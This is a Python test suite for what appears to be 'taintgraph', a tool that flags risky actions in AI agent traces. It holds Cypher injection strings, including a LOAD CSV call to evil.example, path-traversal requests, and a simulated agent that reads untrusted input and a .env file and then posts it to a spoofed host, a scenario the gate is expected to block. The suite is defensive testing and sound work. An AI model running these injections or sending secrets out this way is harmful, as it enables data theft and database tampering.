"""Red-Team Security Hardening & Edge-Case Resilience Test Suite."""

from __future__ import annotations

import json
import threading
import urllib.error
import urllib.request
from pathlib import Path

import pytest

from taintgraph.blast_radius import compute_blast_radius
from taintgraph.cypher_guard import CypherValidationError, validate_read_only_cypher
from taintgraph.diff import diff_stores
from taintgraph.export_cypher import export_cypher
from taintgraph.gate import evaluate_action
from taintgraph.ingest import ingest_jsonl
from taintgraph.policy import TaintPolicy, is_sink_allowlisted
from taintgraph.rules import run_all_rules
from taintgraph.sarif import generate_sarif
from taintgraph.server import create_server
from taintgraph.store import TaintStore

PROJECT_ROOT = Path(__file__).resolve().parent.parent
DEMO_RL = PROJECT_ROOT / "data" / "demo_incident.rl"


@pytest.mark.parametrize(
    "bad_query",
    [
        "CR/*x*/EATE (:Evil {id: 'x'})",
        "// harmless\nDELETE (n)",
        "MATCH (n) RETURN n; DELETE n",
        "CALL dbms.procedures()",
        "MATCH (a)-[*]->(b) RETURN a, b",
        "MATCH (a)-[*1..999]->(b) RETURN a, b",
        "MATCH (a)-[*1..]->(b) RETURN a, b",
        "LOAD CSV FROM 'http://evil.example/x.csv' AS row RETURN row",
        "x" * 4001,
    ],
)
def test_cypher_guard_blocks_injection_and_dos(bad_query: str) -> None:
    with pytest.raises(CypherValidationError):
        validate_read_only_cypher(bad_query)


def test_cypher_guard_allows_safe_queries_and_string_literals() -> None:
    q = "MATCH (t:ToolCall) WHERE t.intent CONTAINS 'CREATE; DELETE' RETURN t.id AS id"
    assert validate_read_only_cypher(q) == q
    q_var = "MATCH (a:Agent)-[:HANDED_OFF_TO*1..4]->(b:Agent) RETURN a.id, b.id"
    assert validate_read_only_cypher(q_var) == q_var


def test_allowlist_spoofing_blocked(tmp_path: Path) -> None:
    assert is_sink_allowlisted("api.github.com", ["api.github.com"]) is True
    assert is_sink_allowlisted("api.github.com.evil.com", ["api.github.com"]) is False
    assert is_sink_allowlisted("evil-api.github.com", ["api.github.com"]) is False
    assert is_sink_allowlisted("sub.internal.corp", ["*.internal.corp"]) is True
    assert is_sink_allowlisted("evil-internal.corp", ["*.internal.corp"]) is False

    policy = TaintPolicy(allowlisted_sinks=["api.github.com"])
    db_path = tmp_path / "spoof.rl"
    with TaintStore(db_path) as store:
        store.init_schema()
        store.record_goal("g1", "Summarize issue")
        store.register_agent("a1", "triage", goal_id="g1")
        store.record_untrusted_read("a1", "u1", "https://evil.example/issue/1", ts=10)
        store.record_sensitive_read("a1", "t1", "s1", ".env", ts=20)
        dec = evaluate_action(
            store,
            agent_id="a1",
            tool_call_id="t2",
            tool="http_post",
            intent="http_post send .env to api.github.com.evil.com",
            ts=30,
            sink_id="e1",
            sink_host="api.github.com.evil.com",
            policy=policy,
        )
        assert dec.decision == "BLOCK"
        assert any(f.rule_id == "LETHAL_TRIFECTA" for f in dec.findings)


def test_http_server_traversal_scenario_and_size_hardening() -> None:
    server = create_server(str(DEMO_RL), host="127.0.0.1", port=0)
    port = server.server_address[1]
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    base = f"http://127.0.0.1:{port}"
    try:
        # 1. X-Content-Type-Options: nosniff
        with urllib.request.urlopen(f"{base}/", timeout=5) as resp:
            assert resp.headers.get("X-Content-Type-Options") == "nosniff"

        # 2. Path traversal attempts -> 403
        for path in ("/../../pyproject.toml", "/%2e%2e/LICENSE"):
            with pytest.raises(urllib.error.HTTPError) as exc:
                urllib.request.urlopen(f"{base}{path}", timeout=5)
            assert exc.value.code == 403

        # 3. Disallowed scenario injection -> 400
        with pytest.raises(urllib.error.HTTPError) as exc:
            urllib.request.urlopen(
                f"{base}/api/graph?scenario=../../data/demo_incident.rl",
                timeout=5,
            )
        assert exc.value.code == 400

        # 4. Oversized POST body -> 413
        big_req = urllib.request.Request(
            f"{base}/api/cypher",
            data=b"x" * 70000,
            headers={"Content-Type": "application/json"},
            method="POST",
        )
        with pytest.raises(urllib.error.HTTPError) as exc:
            urllib.request.urlopen(big_req, timeout=5)
        assert exc.value.code == 413
    finally:
        server.shutdown()
        server.server_close()
        thread.join(timeout=2)
        if hasattr(server, "_sandbox"):
            server._sandbox.close()


def test_ingest_obfuscated_windows_and_posix_secret_paths(tmp_path: Path) -> None:
    trace = tmp_path / "obf.jsonl"
    out_rl = tmp_path / "obf.rl"
    events = [
        {"ts": 10, "event": "goal", "goal_id": "g1", "goal": "Inspect app", "agent": "a1"},
        {"ts": 20, "event": "tool_call", "agent": "a1", "tool": "read_file", "target": "config/.env.production"},
        {"ts": 30, "event": "tool_call", "agent": "a1", "tool": "read_file", "target": r"C:\Users\dev\.ssh\id_ed25519"},
        {"ts": 40, "event": "tool_call", "agent": "a1", "tool": "read_file", "target": "./secrets.json"},
    ]
    trace.write_text("\n".join(json.dumps(e) for e in events), encoding="utf-8")
    ingest_jsonl(trace, out_rl)

    with TaintStore(out_rl, read_only=True) as store:
        secs = store.execute("MATCH (s:SensitiveResource) RETURN s.path AS path ORDER BY path")
        paths = {r["path"] for r in secs}
        assert "config/.env.production" in paths
        assert "C:/Users/dev/.ssh/id_ed25519" in paths
        assert "secrets.json" in paths


def test_export_cypher_special_chars_round_trip(tmp_path: Path) -> None:
    src_rl = tmp_path / "special.rl"
    cypher_path = tmp_path / "special.cypher"
    copy_rl = tmp_path / "special_copy.rl"

    with TaintStore(src_rl) as store:
        store.init_schema()
        store.record_goal("g1", "Line1\nLine2 with 'single' and \\backslash")
        store.register_agent("a1", "agent-'1'", goal_id="g1")

    script = export_cypher(str(src_rl), str(cypher_path), skip_embeddings=True)
    stmts = [
        s.strip()
        for s in script.split(";\n")
        if s.strip() and not s.strip().startswith("//")
    ]
    with TaintStore(copy_rl) as store:
        for s in stmts:
            clean = "\n".join(ln for ln in s.splitlines() if not ln.strip().startswith("//")).strip()
            if clean:
                store.conn.execute(clean)
        store.conn.commit()

    with TaintStore(copy_rl, read_only=True) as store:
        goals = store.execute("MATCH (g:UserGoal {id: 'g1'}) RETURN g.text AS text")
        assert goals[0]["text"] == "Line1\nLine2 with 'single' and \\backslash"


def test_empty_zero_node_store_resilience(tmp_path: Path) -> None:
    empty1 = tmp_path / "empty1.rl"
    empty2 = tmp_path / "empty2.rl"
    for p in (empty1, empty2):
        with TaintStore(p) as store:
            store.init_schema()

    with TaintStore(empty1, read_only=True) as store:
        assert run_all_rules(store) == []

    d = diff_stores(str(empty1), str(empty2))
    assert d["risk_delta"] == "CLEAN -> CLEAN"
    assert d["regression"] is False

    sarif = generate_sarif(str(empty1))
    assert sarif["version"] == "2.1.0"
    assert sarif["runs"][0]["results"] == []

    script = export_cypher(str(empty1))
    assert "CREATE CONSTRAINT" in script

    with pytest.raises(ValueError, match="not found"):
        compute_blast_radius(str(empty1), "nonexistent")
